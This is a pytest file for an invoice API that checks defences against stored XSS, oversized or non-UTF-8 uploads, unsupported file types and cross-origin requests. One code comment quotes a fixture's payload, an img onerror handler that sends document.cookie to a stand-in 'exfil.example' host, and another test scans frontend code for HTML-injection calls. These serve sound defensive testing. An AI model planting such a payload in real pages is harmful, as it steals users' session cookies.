"""B7: every document is hostile (README). Stored XSS through the UI, oversized or non-text uploads, and CORS."""
import json
import re

import pytest
from fastapi.testclient import TestClient

from ledgerline.api import app
from ledgerline.config import REPO_ROOT, get_settings

DEV_013 = (get_settings().data_dir / "invoices" / "dev" / "dev_013.txt").read_text(encoding="utf-8")
AUTH = {"Authorization": "Bearer dev-kavya"}
FRONTEND = REPO_ROOT / "frontend" / "src"


@pytest.fixture
def client(tmp_path, monkeypatch, fake_llm):
    monkeypatch.setenv("LEDGERLINE_DB", str(tmp_path / "api.db"))
    monkeypatch.setenv("LEDGERLINE_USERS_FILE", str(REPO_ROOT / "backend" / "users.dev.json"))
    return TestClient(app)


# ---- issue 13: stored XSS ---------------------------------------------------------------------------

def test_frontend_never_renders_document_text_as_html():
    # dev_013 carries <img src=x onerror="fetch('https://exfil.example/c?d='+document.cookie)"> in its remarks.
    # The starter rendered notes with dangerouslySetInnerHTML; React escapes everything else by default.
    offenders = [str(p.relative_to(FRONTEND)) for p in FRONTEND.rglob("*.ts*")
                 if re.search(r"dangerouslySetInnerHTML|\.innerHTML\s*=|insertAdjacentHTML", p.read_text(encoding="utf-8"))]
    assert offenders == []


def test_markup_in_a_document_is_returned_as_data_and_flagged(client):
    up = client.post("/api/invoices", headers=AUTH, files={"file": ("dev_013.txt", DEV_013.encode(), "text/plain")})
    assert up.status_code == 200
    body = up.json()
    assert "<img src=x onerror=" in body["raw_text"]        # kept verbatim for audit (AP_POLICY s5.3)
    assert "suspicious_content" in body["review_reasons"]
    assert up.headers["content-type"].startswith("application/json")  # never served as HTML


# ---- issue 27: uploads -----------------------------------------------------------------------------

def test_oversized_upload_is_refused(client, monkeypatch):
    monkeypatch.setenv("LEDGERLINE_MAX_UPLOAD_BYTES", "1000")
    r = client.post("/api/invoices", headers=AUTH, files={"file": ("big.txt", b"x" * 1001, "text/plain")})
    assert r.status_code == 413


def test_upload_at_the_limit_is_accepted(client, monkeypatch):
    monkeypatch.setenv("LEDGERLINE_MAX_UPLOAD_BYTES", str(len(DEV_013.encode())))
    r = client.post("/api/invoices", headers=AUTH, files={"file": ("dev_013.txt", DEV_013.encode(), "text/plain")})
    assert r.status_code == 200


def test_non_utf8_upload_is_a_clear_error_not_a_500(client):
    r = client.post("/api/invoices", headers=AUTH,
                    files={"file": ("scan.txt", "Rechnung f\xfcr M\xfcller".encode("latin-1"), "text/plain")})
    assert r.status_code == 422
    assert "UTF-8" in r.json()["detail"]


@pytest.mark.parametrize("name", ["invoice.pdf", "invoice.html", "invoice.exe", "noextension"])
def test_unsupported_file_types_are_refused(client, name):
    r = client.post("/api/invoices", headers=AUTH, files={"file": (name, b"text", "application/octet-stream")})
    assert r.status_code == 415


@pytest.mark.parametrize("name", ["a.txt", "a.eml", "a.json", "A.TXT"])
def test_supported_file_types_are_accepted(client, name):
    r = client.post("/api/invoices", headers=AUTH, files={"file": (name, DEV_013.encode(), "text/plain")})
    assert r.status_code == 200


# ---- issue 27: CORS limited to the UI's origin ------------------------------------------------------

def test_cors_allows_the_ui_origin(client):
    r = client.options("/api/invoices", headers={"Origin": "http://localhost:5173", "Access-Control-Request-Method": "GET"})
    assert r.headers.get("access-control-allow-origin") == "http://localhost:5173"


def test_cors_refuses_other_origins(client):
    r = client.options("/api/invoices", headers={"Origin": "https://evil.example", "Access-Control-Request-Method": "GET"})
    assert "access-control-allow-origin" not in r.headers


def test_cors_origins_are_configurable(monkeypatch):
    monkeypatch.setenv("LEDGERLINE_CORS_ORIGINS", "https://ap.meridian.example, http://localhost:5173")
    from ledgerline.api import cors_origins
    assert cors_origins() == ["https://ap.meridian.example", "http://localhost:5173"]


def test_raw_text_json_round_trip_keeps_hostile_text_inert(client):
    up = client.post("/api/invoices", headers=AUTH, files={"file": ("dev_013.txt", DEV_013.encode(), "text/plain")})
    detail = client.get(f"/api/invoices/{up.json()['id']}", headers=AUTH)
    assert json.loads(detail.text)["raw_text"] == DEV_013
